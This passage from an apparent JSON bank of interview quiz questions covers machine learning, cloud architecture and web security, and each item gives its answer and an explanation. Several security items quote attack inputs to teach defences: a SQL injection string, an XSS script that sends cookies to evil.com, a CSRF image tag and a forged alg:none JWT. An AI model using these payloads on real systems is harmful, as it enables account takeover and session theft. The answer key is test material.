        "text": "Batch Normalization"
      }
    ],
    "correctOption": "A",
    "explanation": "L1 regularization adds the penalty `lambda * sum(|w_i|)` to the loss function. Geometrically, its diamond-shaped constraint boundary intersects cost contours on the axes, driving non-informative feature weights strictly to 0, functioning as an automated feature selector. L2 (Ridge) shrinks weights close to zero, but rarely exactly zero.",
    "keyTakeaway": "L1 (Lasso) penalty forces coefficients to exact zero, creating sparse models for automated feature selection.",
    "companies": [
      "Pfizer",
      "Microsoft",
      "Google",
      "Infosys"
    ],
    "tags": [
      "l1-l2",
      "lasso-ridge",
      "regularization",
      "feature-selection"
    ]
  },
  {
    "id": 65,
    "topic": "Machine Learning",
    "subtopic": "Tree-based Models & Ensemble Learning",
    "difficulty": "Intermediate",
    "scenario": "A single Decision Tree model achieves 100% accuracy on training data but only 68% on testing data. The engineer switches to a Random Forest with 500 trees, improving test accuracy to 89%.",
    "question": "Why does a Random Forest generalize so much better than an individual deep decision tree?",
    "options": [
      {
        "id": "A",
        "text": "Bagging (Bootstrap Aggregation) and feature subsampling decorrelate individual trees; averaging their predictions reduces variance without increasing bias."
      },
      {
        "id": "B",
        "text": "Random Forest eliminates the need for test data."
      },
      {
        "id": "C",
        "text": "Random Forest uses gradient descent backpropagation across trees."
      },
      {
        "id": "D",
        "text": "Random Forest converts decision trees into support vector machines."
      }
    ],
    "correctOption": "A",
    "explanation": "Individual deep decision trees have high variance and overfit training noise. Random Forest trains multiple trees on bootstrap samples of the data and restricts split considerations to random feature subsets. Averaging uncorrelated trees cancels individual variance while preserving overall accuracy.",
    "keyTakeaway": "Random Forests reduce variance through bagging and feature subsampling, stabilizing predictions without raising bias.",
    "companies": [
      "Amazon",
      "Zoho",
      "Accenture",
      "Freshworks"
    ],
    "tags": [
      "random-forest",
      "decision-trees",
      "bagging",
      "ensemble-learning"
    ]
  },
  {
    "id": 66,
    "topic": "Machine Learning",
    "subtopic": "Unsupervised Clustering & K-Means",
    "difficulty": "Intermediate",
    "scenario": "An e-commerce platform clusters customer purchasing behavior using K-Means. Feature 1 is `annual_income` (ranging from $20,000 to $500,000). Feature 2 is `app_logins_per_week` (ranging from 1 to 10). The resulting clusters reflect only annual income, ignoring login activity.",
    "question": "What is the reason for this distortion, and how must it be resolved?",
    "options": [
      {
        "id": "A",
        "text": "K-Means relies on Euclidean distance; large magnitude features dominate the metric. Features must be standardized (e.g. `StandardScaler`) prior to clustering."
      },
      {
        "id": "B",
        "text": "K-Means only works on categorical variables."
      },
      {
        "id": "C",
        "text": "The number of clusters K was set to an odd number."
      },
      {
        "id": "D",
        "text": "Income should be converted into Roman numerals."
      }
    ],
    "correctOption": "A",
    "explanation": "K-Means computes Euclidean distance `sqrt((x1 - x2)^2 + (y1 - y2)^2)`. A difference of $10,000 in income dwarfs a difference of 5 app logins by millions when squared. Unscaled features render smaller magnitude features completely irrelevant.",
    "keyTakeaway": "Distance-based algorithms (K-Means, KNN, SVM, PCA) require feature scaling to prevent high-magnitude features from dominating.",
    "companies": [
      "Walmart",
      "Amazon",
      "Target",
      "Payoda"
    ],
    "tags": [
      "k-means",
      "clustering",
      "feature-scaling",
      "euclidean-distance"
    ]
  },
  {
    "id": 67,
    "topic": "Machine Learning",
    "subtopic": "Deep Learning & Activation Functions",
    "difficulty": "Intermediate",
    "scenario": "A 20-layer deep neural network using Sigmoid activation functions `sigma(z) = 1 / (1 + e^-z)` fails to train; weight updates in the earliest layers are practically zero after thousands of iterations.",
    "question": "What fundamental problem caused early layer weights to freeze, and which activation function mitigates this?",
    "options": [
      {
        "id": "A",
        "text": "Vanishing Gradient Problem; the derivative of Sigmoid caps at 0.25, so multiplying through 20 layers exponentially diminishes gradients. Mitigate by using ReLU (Rectified Linear Unit)."
      },
      {
        "id": "B",
        "text": "Exploding Gradient Problem; mitigate by removing bias terms."
      },
      {
        "id": "C",
        "text": "Dead Neuron Problem caused by learning rates exceeding 100."
      },
      {
        "id": "D",
        "text": "Convolutional stride mismatches."
      }
    ],
    "correctOption": "A",
    "explanation": "During backpropagation, gradients propagate backward via the chain rule. Because `d/dz(sigmoid)` has a maximum value of 0.25 (and approaches 0 for large |z|), multiplying 20 small fractions shrinks gradients to near zero before reaching early layers. ReLU (`max(0, z)`) has a constant derivative of 1 for positive inputs, eliminating vanishing gradients.",
    "keyTakeaway": "Sigmoid causes vanishing gradients in deep networks. ReLU maintains a gradient of 1 for positive activations, allowing deep backpropagation.",
    "companies": [
      "Google",
      "Meta",
      "NVIDIA",
      "Microsoft"
    ],
    "tags": [
      "vanishing-gradient",
      "activation-functions",
      "relu",
      "deep-learning"
    ]
  },
  {
    "id": 68,
    "topic": "Machine Learning",
    "subtopic": "Gradient Boosting (XGBoost / LightGBM)",
    "difficulty": "Advanced",
    "scenario": "A team transitions their tabular prediction pipeline from Random Forest to XGBoost. The validation score initially improves, but as `n_estimators` reaches 1,000 with a learning rate of 0.3, the model begins severely overfitting.",
    "question": "Unlike Random Forest where adding more trees does not cause overfitting, why does Gradient Boosting overfit with too many trees, and how should it be tuned?",
    "options": [
      {
        "id": "A",
        "text": "Gradient Boosting fits each new tree to the residual errors of preceding trees sequentially; too many trees will eventually memorize noise. Tune using Early Stopping on validation loss and a lower learning rate (shrinkage)."
      },
      {
        "id": "B",
        "text": "Gradient Boosting uses random weight sampling."
      },
      {
        "id": "C",
        "text": "XGBoost requires GPUs to prevent overfitting."
      },
      {
        "id": "D",
        "text": "Trees in XGBoost are unpruned by default."
      }
    ],
    "correctOption": "A",
    "explanation": "Random Forest builds independent trees in parallel; adding more trees simply smooths the variance asymptote without overfitting. In contrast, Gradient Boosting is sequential: each successive tree focuses specifically on correcting the remaining residual errors of previous trees. Left unchecked, it will eventually fit the noise of individual training points.",
    "keyTakeaway": "Boosting models overfit if tree count is too high; use early stopping and low learning rates to control capacity.",
    "companies": [
      "Amazon",
      "Uber",
      "Kaggle",
      "Deloitte"
    ],
    "tags": [
      "xgboost",
      "gradient-boosting",
      "overfitting",
      "early-stopping"
    ]
  },
  {
    "id": 69,
    "topic": "Machine Learning",
    "subtopic": "Precision vs Recall Trade-Off",
    "difficulty": "Beginner",
    "scenario": "An AI system is deployed in a hospital for early malignant tumor screening from X-ray scans. A false negative (missing a tumor) can lead to patient death, while a false positive (flagging a benign spot) merely results in a safe follow-up biopsy.",
    "question": "Which metric should the machine learning threshold be calibrated to maximize?",
    "options": [
      {
        "id": "A",
        "text": "Recall (Sensitivity), to ensure as close to 100% of actual positive cancer cases are detected."
      },
      {
        "id": "B",
        "text": "Precision, to ensure no false alarms are generated."
      },
      {
        "id": "C",
        "text": "Specificity only."
      },
      {
        "id": "D",
        "text": "Cosine similarity."
      }
    ],
    "correctOption": "A",
    "explanation": "Recall is `TP / (TP + FN)`. When false negatives carry lethal consequences (medical diagnosis, critical security breaches), the decision threshold must be adjusted to maximize Recall, accepting lower Precision (more follow-up checks) to ensure virtually zero missed cases.",
    "keyTakeaway": "When false negatives have high costs (healthcare, fraud, safety), optimize the model threshold for high Recall.",
    "companies": [
      "Philips",
      "GE Healthcare",
      "Google Health",
      "Siemens"
    ],
    "tags": [
      "precision-recall",
      "sensitivity",
      "medical-ml",
      "decision-threshold"
    ]
  },
  {
    "id": 70,
    "topic": "Machine Learning",
    "subtopic": "Dimensionality Reduction (PCA)",
    "difficulty": "Intermediate",
    "scenario": "A computer vision model processes 10,000-dimensional raw pixel vectors. To accelerate training without losing informative variance, the team applies Principal Component Analysis (PCA) to reduce dimensions to 100.",
    "question": "What mathematical criterion does PCA maximize when projecting high-dimensional data onto orthogonal principal axes?",
    "options": [
      {
        "id": "A",
        "text": "Variance of the projected data while minimizing reconstruction error."
      },
      {
        "id": "B",
        "text": "Class separation margin (similar to SVM)."
      },
      {
        "id": "C",
        "text": "Non-linear entropy."
      },
      {
        "id": "D",
        "text": "Sum of absolute coordinate values."
      }
    ],
    "correctOption": "A",
    "explanation": "PCA finds orthogonal eigenvectors (principal components) along which data variance is maximized. Projecting onto these directions preserves the maximum possible spread of the original dataset while minimizing the squared reconstruction error between original and projected points.",
    "keyTakeaway": "PCA finds orthogonal axes of maximal variance, compressing dimensional volume while preserving information spread.",
    "companies": [
      "Apple",
      "Google",
      "Microsoft",
      "TCS"
    ],
    "tags": [
      "pca",
      "dimensionality-reduction",
      "unsupervised-learning",
      "variance"
    ]
  },
  {
    "id": 71,
    "topic": "Cloud Computing",
    "subtopic": "Serverless Architecture & Cold Starts",
    "difficulty": "Intermediate",
    "scenario": "A fintech application migrates its payment microservice to AWS Lambda / Google Cloud Functions. Users report that the first transaction of the morning takes 4.5 seconds to complete, while all subsequent requests take only 60 milliseconds.",
    "question": "What is the technical cause of this first-request latency spike, and how can it be mitigated in production?",
    "options": [
      {
        "id": "A",
        "text": "Cold Start latency: the cloud platform must initialize a new container, download the runtime environment, and load application dependencies. Mitigate by provisioning concurrency (warm instances) or keeping container images lean."
      },
      {
        "id": "B",
        "text": "The database was asleep and needed rebooting."
      },
      {
        "id": "C",
        "text": "DNS records expire every morning at 6 AM."
      },
      {
        "id": "D",
        "text": "Serverless functions only support single-threaded execution."
      }
    ],
    "correctOption": "A",
    "explanation": "When a serverless function receives a request after being idle, the cloud provider provisions a microVM/container, downloads code, starts the runtime (JVM/Node/Python), and executes initialization blocks. Provisioned Concurrency pre-warms container instances, eliminating cold-start delays.",
    "keyTakeaway": "Serverless cold starts occur during initial container initialization; provisioned concurrency pre-warms instances for latency-critical paths.",
    "companies": [
      "AWS",
      "Google Cloud",
      "Microsoft Azure",
      "Payoda"
    ],
    "tags": [
      "serverless",
      "aws-lambda",
      "cold-start",
      "cloud-architecture"
    ]
  },
  {
    "id": 72,
    "topic": "Cloud Computing",
    "subtopic": "Microservices Resiliency (Circuit Breaker)",
    "difficulty": "Intermediate",
    "scenario": "In a distributed e-commerce architecture, the `OrderService` calls the external `CurrencyConversionService` synchronously. The currency service experiences an outage and stops responding. Within 30 seconds, all worker threads in `OrderService` become exhausted waiting on socket timeouts, taking down the entire shopping cart.",
    "question": "Which cloud resiliency pattern prevents this cascading failure by failing fast when a downstream dependency is unhealthy?",
    "options": [
      {
        "id": "A",
        "text": "Circuit Breaker Pattern"
      },
      {
        "id": "B",
        "text": "Saga Pattern"
      },
      {
        "id": "C",
        "text": "CQRS (Command Query Responsibility Segregation)"
      },
      {
        "id": "D",
        "text": "Ambassador Pattern"
      }
    ],
    "correctOption": "A",
    "explanation": "The Circuit Breaker pattern (implemented in Resilience4j, Envoy, Istio) monitors failure rates. When downstream failures cross a threshold, the circuit 'opens', immediately failing fast or returning fallback responses without blocking threads on timeouts. Once healthy, it enters 'half-open' and resumes traffic.",
    "keyTakeaway": "Circuit Breakers prevent cascading outages by failing fast when downstream services become unresponsive.",
    "companies": [
      "Netflix",
      "Amazon",
      "Uber",
      "Zoho"
    ],
    "tags": [
      "circuit-breaker",
      "resilience",
      "microservices",
      "cascading-failure"
    ]
  },
  {
    "id": 73,
    "topic": "Cloud Computing",
    "subtopic": "Kubernetes Autoscaling & Flapping",
    "difficulty": "Advanced",
    "scenario": "A Kubernetes Horizontal Pod Autoscaler (HPA) scales pods from 5 to 50 during a CPU spike. As soon as the 50 pods start, total CPU utilization drops below the threshold, so HPA immediately scales down to 5. The 5 pods are overloaded again, repeating a continuous scale-up and scale-down cycle every 2 minutes.",
    "question": "What is this autoscaler behavior called, and which configuration stabilizes it?",
    "options": [
      {
        "id": "A",
        "text": "Autoscaler Thrashing / Flapping; stabilize by configuring scale-down stabilization windows (`stabilizationWindowSeconds`) and cooling periods in the HPA behavior policy."
      },
      {
        "id": "B",
        "text": "Node Eviction; stabilize by deleting the Kubernetes cluster."
      },
      {
        "id": "C",
        "text": "OOMKilled cycle; stabilize by removing CPU limits."
      },
      {
        "id": "D",
        "text": "DNS flapping; stabilize by disabling CoreDNS."
      }
    ],
    "correctOption": "A",
    "explanation": "Autoscaler Flapping occurs when rapid changes in metric values trigger rapid alternating scale-up and scale-down actions. Kubernetes HPA provides `behavior.scaleDown.stabilizationWindowSeconds` (typically 300 seconds), ensuring scale-down only proceeds if metrics stay low across an extended observation window.",
    "keyTakeaway": "Configure stabilization windows and cooldown periods on autoscalers to prevent disruptive flapping cycles.",
    "companies": [
      "Google",
      "Red Hat",
      "Amazon",
      "Microsoft"
    ],
    "tags": [
      "kubernetes",
      "hpa",
      "autoscaling",
      "flapping"
    ]
  },
  {
    "id": 74,
    "topic": "Cloud Computing",
    "subtopic": "High Availability & Multi-AZ Failover",
    "difficulty": "Intermediate",
    "scenario": "An enterprise relational database runs in AWS RDS with Multi-AZ deployment enabled. An unexpected hardware failure knocks out the primary database instance in Availability Zone A (AZ-a).",
    "question": "What automated sequence of actions occurs during the Multi-AZ failover?",
    "options": [
      {
        "id": "A",
        "text": "RDS automatically flips the canonical database DNS record (CNAME) to point to the synchronous standby replica in AZ-b; failover completes in 60-120 seconds with zero data loss."
      },
      {
        "id": "B",
        "text": "The database restores from last night's S3 snapshot, losing up to 24 hours of data."
      },
      {
        "id": "C",
        "text": "The entire VPC is terminated and recreated in another cloud region."
      },
      {
        "id": "D",
        "text": "Application servers must be manually reconfigured with a new IP address."
      }
    ],
    "correctOption": "A",
    "explanation": "Multi-AZ uses synchronous physical replication between the primary and standby instances in two separate physical data centers. When the primary fails, AWS updates the DNS CNAME record of the DB endpoint to route to the standby instance, ensuring automated recovery with zero data loss (RPO = 0).",
    "keyTakeaway": "Multi-AZ replication maintains a synchronous standby; failover swaps the DNS CNAME automatically without changing connection strings.",
    "companies": [
      "AWS",
      "Microsoft",
      "Salesforce",
      "Accenture"
    ],
    "tags": [
      "multi-az",
      "high-availability",
      "database-failover",
      "cloud"
    ]
  },
  {
    "id": 75,
    "topic": "Cloud Computing",
    "subtopic": "Storage Tiers & Lifecycle Management",
    "difficulty": "Beginner",
    "scenario": "A medical imaging platform generates 50TB of patient scans monthly. Regulatory law mandates storing scans for 7 years. 95% of scan accesses occur within the first 30 days after creation; after that, scans are accessed less than once a year.",
    "question": "Which cloud storage lifecycle strategy minimizes monthly operational expenditure while remaining compliant?",
    "options": [
      {
        "id": "A",
        "text": "Store in S3 Standard for 30 days, transition to S3 Glacier Flexible / Deep Archive after 30 days via automated lifecycle rules, and delete after 7 years."
      },
      {
        "id": "B",
        "text": "Keep all 50TB monthly files in hot S3 Standard permanently."
      },
      {
        "id": "C",
        "text": "Download all files onto local office USB hard drives."
      },
      {
        "id": "D",
        "text": "Store files in ephemeral EC2 instance store volumes."
      }
    ],
    "correctOption": "A",
    "explanation": "Cloud object storage (S3, GCS, Azure Blob) offers tiered storage: Standard for frequent access (~$0.023/GB) and Archive/Glacier Deep Archive for long-term retention (~$0.00099/GB, over 90% cheaper). Automated lifecycle rules transition objects as they age, slashing storage costs.",
    "keyTakeaway": "Use cloud storage lifecycle policies to transition infrequently accessed compliance data to archival tiers.",
    "companies": [
      "Amazon",
      "Google Cloud",
      "Microsoft",
      "Cognizant"
    ],
    "tags": [
      "cloud-storage",
      "s3-glacier",
      "lifecycle-management",
      "cost-optimization"
    ]
  },
  {
    "id": 76,
    "topic": "Cloud Computing",
    "subtopic": "Disaster Recovery (RTO vs RPO)",
    "difficulty": "Intermediate",
    "scenario": "A financial bank specifies in its business continuity SLA: 'In the event of a catastrophic regional datacenter loss, system operations must be restored within 15 minutes, and maximum allowable transaction data loss must not exceed 0 seconds.'",
    "question": "What are the exact RTO and RPO metrics for this bank, and which DR strategy is required?",
    "options": [
      {
        "id": "A",
        "text": "RTO = 15 minutes, RPO = 0 seconds; requires Active-Active Multi-Region deployment with synchronous replication."
      },
      {
        "id": "B",
        "text": "RTO = 0 seconds, RPO = 15 minutes; requires tape backups."
      },
      {
        "id": "C",
        "text": "RTO = 24 hours, RPO = 1 hour; requires Pilot Light DR."
      },
      {
        "id": "D",
        "text": "RTO and RPO both equal 1 day."
      }
    ],
    "correctOption": "A",
    "explanation": "Recovery Time Objective (RTO) is the duration of downtime to restore business operations (15 minutes). Recovery Point Objective (RPO) is the maximum acceptable data loss measured in time (0 seconds = zero data loss). An RPO of 0 demands synchronous multi-site data replication.",
    "keyTakeaway": "RTO is time to restore service; RPO is acceptable data loss. An RPO of 0 requires synchronous replication.",
    "companies": [
      "JPMorgan Chase",
      "AWS",
      "Deloitte",
      "IBM"
    ],
    "tags": [
      "disaster-recovery",
      "rto",
      "rpo",
      "business-continuity"
    ]
  },
  {
    "id": 77,
    "topic": "Cloud Computing",
    "subtopic": "API Gateway & Rate Limiting",
    "difficulty": "Intermediate",
    "scenario": "A public SaaS API experiences traffic surges that overwhelm backend database connection pools. The architect needs to enforce a global tier rate limit of 100 requests per minute per API key, allowing brief bursts of up to 150 requests.",
    "question": "Which rate limiting algorithm is standard in cloud API Gateways to support burst allowances while enforcing long-term limits?",
    "options": [
      {
        "id": "A",
        "text": "Token Bucket or Leaky Bucket Algorithm"
      },
      {
        "id": "B",
        "text": "Linear Regression"
      },
      {
        "id": "C",
        "text": "Fixed Window Counter without buffers"
      },
      {
        "id": "D",
        "text": "Bubble Sort queue"
      }
    ],
    "correctOption": "A",
    "explanation": "The Token Bucket algorithm adds tokens at a constant rate (e.g. 100 tokens/min). Requests consume a token. If the bucket capacity is 150, clients can burst up to 150 requests immediately as long as tokens are available, while the steady-state consumption is capped at the refill rate.",
    "keyTakeaway": "Token Bucket algorithms accommodate bursty traffic while enforcing average rate limits at API Gateways.",
    "companies": [
      "Cloudflare",
      "Stripe",
      "Amazon",
      "Twilio"
    ],
    "tags": [
      "api-gateway",
      "rate-limiting",
      "token-bucket",
      "cloud"
    ]
  },
  {
    "id": 78,
    "topic": "Cloud Computing",
    "subtopic": "Shared Responsibility Model",
    "difficulty": "Beginner",
    "scenario": "A startup hosts its application on an AWS EC2 Virtual Machine (IaaS). A hacker breaches the server because the operating system was not patched for the Dirty COW Linux kernel vulnerability for two years.",
    "question": "Under the Cloud Shared Responsibility Model, who was responsible for patching the guest operating system?",
    "options": [
      {
        "id": "A",
        "text": "The Customer (the startup); in IaaS, the cloud provider manages security OF the cloud (physical hardware, host hypervisor), while the customer is responsible for security IN the cloud (guest OS, patches, firewall rules)."
      },
      {
        "id": "B",
        "text": "The Cloud Provider (AWS)."
      },
      {
        "id": "C",
        "text": "The Linux Foundation."
      },
      {
        "id": "D",
        "text": "The Domain Registrar."
      }
    ],
    "correctOption": "A",
    "explanation": "In Infrastructure-as-a-Service (IaaS), the cloud provider is responsible for physical data center security, hardware, and hypervisors. The customer owns everything from the guest operating system upward: OS patches, installed software, application security, IAM credentials, and network firewall configuration.",
    "keyTakeaway": "In IaaS, customers are strictly responsible for guest OS patching and application-layer security.",
    "companies": [
      "AWS",
      "Microsoft Azure",
      "Google Cloud",
      "Capgemini"
    ],
    "tags": [
      "shared-responsibility",
      "iaas",
      "cloud-security",
      "compliance"
    ]
  },
  {
    "id": 79,
    "topic": "Cloud Computing",
    "subtopic": "Distributed Caching & Cache Stampede",
    "difficulty": "Advanced",
    "scenario": "A viral news website caches its homepage rendered HTML in Redis with a 10-minute TTL. At the exact second the cache key expires, 20,000 concurrent requests all discover a cache miss simultaneously and hit the backend PostgreSQL database together, crashing the database.",
    "question": "What is this phenomenon called, and which caching strategy mitigates it?",
    "options": [
      {
        "id": "A",
        "text": "Cache Stampede (Thundering Herd Problem); mitigate using Mutex locking (single flight refresh) or Probabilistic Early Expiration (XFetch algorithm)."
      },
      {
        "id": "B",
        "text": "Cache Penetration; mitigate by disabling database indexing."
      },
      {
        "id": "C",
        "text": "Cache Invalidation Error; mitigate by removing the cache layer."
      },
      {
        "id": "D",
        "text": "Redis Memory Fragmentation; mitigate by increasing RAM."
      }
    ],
    "correctOption": "A",
    "explanation": "A Cache Stampede occurs when an intensely accessed hot key expires, causing massive parallel cache misses that flood the underlying database. Solutions include Mutex locks (only the first thread acquires a lock to recompute the value while others wait) or background pre-warming prior to key expiration.",
    "keyTakeaway": "Prevent Cache Stampedes on hot keys using distributed locks or background probabilistic re-computation before TTL expires.",
    "companies": [
      "Reddit",
      "Twitter",
      "Amazon",
      "Meta"
    ],
    "tags": [
      "cache-stampede",
      "thundering-herd",
      "redis",
      "distributed-systems"
    ]
  },
  {
    "id": 80,
    "topic": "Cloud Computing",
    "subtopic": "Serverless Databases & Connection Pooling",
    "difficulty": "Intermediate",
    "scenario": "A mobile application uses AWS Lambda to process user events. During peak traffic, Lambda scales up to 1,000 concurrent container instances. Each instance opens a direct connection to a PostgreSQL database, immediately exhausting the database's `max_connections = 200` limit and crashing requests.",
    "question": "Which architecture pattern resolves connection starvation caused by ephemeral serverless scaling?",
    "options": [
      {
        "id": "A",
        "text": "Deploy a managed connection proxy (e.g. AWS RDS Proxy / PgBouncer) between the serverless functions and the database to pool and multiplex database connections."
      },
      {
        "id": "B",
        "text": "Increase PostgreSQL max_connections to 1,000,000."
      },
      {
        "id": "C",
        "text": "Disable authentication on PostgreSQL."
      },
      {
        "id": "D",
        "text": "Use SQLite instead of PostgreSQL in production."
      }
    ],
    "correctOption": "A",
    "explanation": "Serverless functions cannot share in-memory connection pools across independent ephemeral instances. Rapid horizontal scaling opens thousands of idle connections, overwhelming relational database RAM and processes. A managed connection proxy pools and multiplexes connections, allowing thousands of Lambda functions to share a small set of persistent DB sockets.",
    "keyTakeaway": "Use connection pool proxies (e.g. RDS Proxy, PgBouncer) to protect relational databases from serverless connection surges.",
    "companies": [
      "AWS",
      "Supabase",
      "Microsoft",
      "Zoho"
    ],
    "tags": [
      "connection-pooling",
      "rds-proxy",
      "serverless",
      "postgresql"
    ]
  },
  {
    "id": 81,
    "topic": "Cyber Security",
    "subtopic": "SQL Injection & Parameterization",
    "difficulty": "Beginner",
    "scenario": "A legacy authentication endpoint verifies logins with the following raw query string:\n```sql\nSELECT * FROM users WHERE username = '\" + userInput + \"' AND password = '\" + passInput + \"';\n```\nAn attacker inputs `' OR '1'='1` into the username field and logs in as the administrator without knowing the password.",
    "question": "What vulnerability occurred, and what is the primary defensive code remedy?",
    "options": [
      {
        "id": "A",
        "text": "SQL Injection; resolve by using Parameterized Queries (Prepared Statements) or an ORM, which treats user input strictly as data rather than executable SQL syntax."
      },
      {
        "id": "B",
        "text": "Cross-Site Scripting; resolve by disabling cookies."
      },
      {
        "id": "C",
        "text": "Buffer Overflow; resolve by allocating a larger string."
      },
      {
        "id": "D",
        "text": "Directory Traversal; resolve by restricting file paths."
      }
    ],
    "correctOption": "A",
    "explanation": "Concatenating unescaped user input directly into SQL strings allows attackers to break out of data literals and inject executable SQL commands. Prepared Statements pre-compile the SQL query structure in the database engine, ensuring input variables are bound strictly as parameters, rendering SQL injection impossible.",
    "keyTakeaway": "Never concatenate raw strings into SQL queries; always use parameterized Prepared Statements.",
    "companies": [
      "Amazon",
      "Google",
      "Microsoft",
      "TCS",
      "Accenture"
    ],
    "tags": [
      "sql-injection",
      "prepared-statements",
      "owasp-top-10",
      "appsec"
    ]
  },
  {
    "id": 82,
    "topic": "Cyber Security",
    "subtopic": "Cross-Site Scripting (XSS) & Content Security Policy",
    "difficulty": "Intermediate",
    "scenario": "An online forum displays user comments directly in HTML without sanitization: `<div>' + comment + '</div>`. An attacker posts `<script>fetch('https://evil.com/steal?cookie=' + document.cookie)</script>`. When other users view the thread, their session tokens are stolen.",
    "question": "What type of XSS attack was executed, and which browser HTTP response header provides a robust defense-in-depth barrier against unauthorized script execution?",
    "options": [
      {
        "id": "A",
        "text": "Stored XSS; mitigate using context-aware HTML entity encoding and enforcing a strict Content Security Policy (CSP) header (e.g. `default-src 'self'`)."
      },
      {
        "id": "B",
        "text": "Reflected XSS; mitigate by closing port 80."
      },
      {
        "id": "C",
        "text": "DOM XSS; mitigate by disabling CSS stylesheets."
      },
      {
        "id": "D",
        "text": "Clickjacking; mitigate by setting X-Frame-Options to DENY."
      }
    ],
    "correctOption": "A",
    "explanation": "Stored (Persistent) XSS occurs when malicious input is saved in the database and served to unsuspecting viewers. Defense requires context-aware output encoding (escaping `<`, `>`, `&`, quotes) alongside HTTP Content Security Policy (`Content-Security-Policy: default-src 'self'`), which instructs the browser to block inline `<script>` tags and untrusted external domains.",
    "keyTakeaway": "Combine contextual output encoding with strict Content Security Policy (CSP) headers to neutralize XSS vectors.",
    "companies": [
      "Meta",
      "Google",
      "Twitter",
      "Deloitte"
    ],
    "tags": [
      "xss",
      "stored-xss",
      "content-security-policy",
      "web-security"
    ]
  },
  {
    "id": 83,
    "topic": "Cyber Security",
    "subtopic": "Cross-Site Request Forgery (CSRF)",
    "difficulty": "Intermediate",
    "scenario": "A victim logs into their bank account (`bank.com`). While still logged in, they visit a malicious site (`attacker.com`) which contains hidden HTML: `<img src='https://bank.com/transfer?to=attacker&amount=1000' />`. The victim's browser automatically attaches their `bank.com` session cookies to the request.",
    "question": "Which modern cookie attribute prevents the browser from sending session cookies along with cross-site third-party requests?",
    "options": [
      {
        "id": "A",
        "text": "`SameSite=Strict` or `SameSite=Lax`"
      },
      {
        "id": "B",
        "text": "`HttpOnly`"
      },
      {
        "id": "C",
        "text": "`Secure`"
      },
      {
        "id": "D",
        "text": "`Domain=.bank.com`"
      }
    ],
    "correctOption": "A",
    "explanation": "The `SameSite` cookie attribute controls whether cookies are sent on cross-site requests. `SameSite=Strict` completely blocks cookie transmission if the request originated from another domain. `HttpOnly` protects against XSS cookie theft, but does not stop CSRF automatic cookie attachment.",
    "keyTakeaway": "SameSite=Strict/Lax cookie flags combined with anti-CSRF synchronizer tokens protect authenticated endpoints from CSRF.",
    "companies": [
      "Bank of America",
      "Stripe",
      "Amazon",
      "Cognizant"
    ],
    "tags": [
      "csrf",
      "samesite-cookies",
      "session-hijacking",
      "owasp"
    ]
  },
  {
    "id": 84,
    "topic": "Cyber Security",
    "subtopic": "JSON Web Token (JWT) Security",
    "difficulty": "Advanced",
    "scenario": "An API validates JWTs by decoding the header and verifying the signature. An attacker modifies the JWT header from `{\"alg\": \"RS256\"}` to `{\"alg\": \"none\"}`, removes the signature segment, and alters the payload to `{\"role\": \"admin\"}`. The API accepts the token and grants superuser permissions.",
    "question": "What architectural flaw allowed this privilege escalation, and how is it secured?",
    "options": [
      {
        "id": "A",
        "text": "The JWT verification library trustingly respected the token's header algorithm without enforcing an expected algorithm whitelist; the server must strictly enforce expected signing algorithms and reject `alg: none`."
      },
      {
        "id": "B",
        "text": "JWT tokens must never be used over HTTPS."
      },
      {
        "id": "C",
        "text": "The signature was encrypted with the wrong public key."
      },
      {
        "id": "D",
        "text": "JWT tokens should always be stored in localStorage."
      }
    ],
    "correctOption": "A",
    "explanation": "The 'None Algorithm' vulnerability occurs when verification libraries blindly parse the `alg` header from untrusted clients. If `none` is accepted, signature verification is bypassed. Secure implementations whitelist allowed algorithms (e.g., `algorithms=['RS256']`) and explicitly forbid `none`.",
    "keyTakeaway": "Explicitly whitelist allowed JWT signature algorithms on the server to prevent algorithm substitution attacks.",
    "companies": [
      "Auth0",
      "Okta",
      "Google",
      "Microsoft"
    ],
    "tags": [
      "jwt",
      "none-algorithm",
      "authentication",
      "api-security"
    ]
  },
  {
    "id": 85,
    "topic": "Cyber Security",
    "subtopic": "Cryptographic Hashing & Password Storage",
    "difficulty": "Intermediate",
    "scenario": "A security audit discovers that a company hashes user passwords using `SHA-256(password + salt)` before storing them in the database.",
    "question": "Why is SHA-256 considered unsafe for password hashing despite using a unique salt, and which algorithms should be used instead?",
    "options": [
      {
        "id": "A",
        "text": "SHA-256 is a fast cryptographic hash designed for high-throughput checksums; modern GPUs can compute billions of SHA-256 hashes per second to crack passwords. Use slow, adaptive, memory-hard hashing algorithms like Argon2, Bcrypt, or PBKDF2."
      },
      {
        "id": "B",
        "text": "SHA-256 is an asymmetric encryption cipher."
      },
      {
        "id": "C",
        "text": "SHA-256 has been mathematically cracked by quantum computers."
      },
      {
        "id": "D",
        "text": "Passwords should be stored using reversible AES-256 encryption."
      }
    ],
    "correctOption": "A",
    "explanation": "Standard cryptographic hashes (SHA-256, MD5) are engineered for speed (verifying gigabytes per second). A modern GPU cluster can test billions of salted SHA-256 combinations per second using brute force. Password hashing algorithms (Argon2id, Bcrypt) incorporate computational cost and memory-hardness to make offline brute-force cracking prohibitively expensive.",
    "keyTakeaway": "Use memory-hard, computationally expensive functions like Argon2id or Bcrypt for password storage, never fast general hashes like SHA-256.",
    "companies": [
      "1Password",
      "Okta",
      "Amazon",
      "Payoda"
    ],
    "tags": [
      "password-hashing",
      "bcrypt",
      "argon2",
      "cryptography"
    ]
  },
  {
    "id": 86,
    "topic": "Cyber Security",
    "subtopic": "Man-In-The-Middle & SSL/TLS Pinning",
    "difficulty": "Intermediate",
    "scenario": "A mobile banking app runs on a compromised Android device where a malicious root Certificate Authority (CA) has been installed in the OS trust store. When the app makes API calls, a proxy intercepts the traffic and inspects plaintext account balances.",
    "question": "Which security measure embedded in mobile applications ensures that the app only trusts its own hardcoded backend public key certificate, rejecting rogue OS certificates?",
    "options": [
      {
        "id": "A",
        "text": "SSL / Certificate Pinning (Public Key Pinning)"
      },
      {
        "id": "B",
        "text": "Base64 payload obfuscation"
      },
      {
        "id": "C",
        "text": "Enabling GZIP compression"
      },
      {
        "id": "D",
        "text": "Using HTTP Basic Auth"
      }
    ],
    "correctOption": "A",
    "explanation": "Certificate Pinning hardcodes the server's expected public key or certificate hash inside the client application. During the TLS handshake, the app verifies the server's certificate against its internal pin, rejecting the connection even if a compromised OS root CA vouches for an imposter certificate.",
    "keyTakeaway": "Certificate Pinning prevents Man-In-The-Middle attacks on untrusted devices by hardcoding expected server cryptographic keys.",
    "companies": [
      "Google",
      "Square",
      "PayPal",
      "Apple"
    ],
    "tags": [
      "ssl-pinning",
      "mitm",
      "mobile-security",
      "tls"
    ]
  },
  {
    "id": 87,
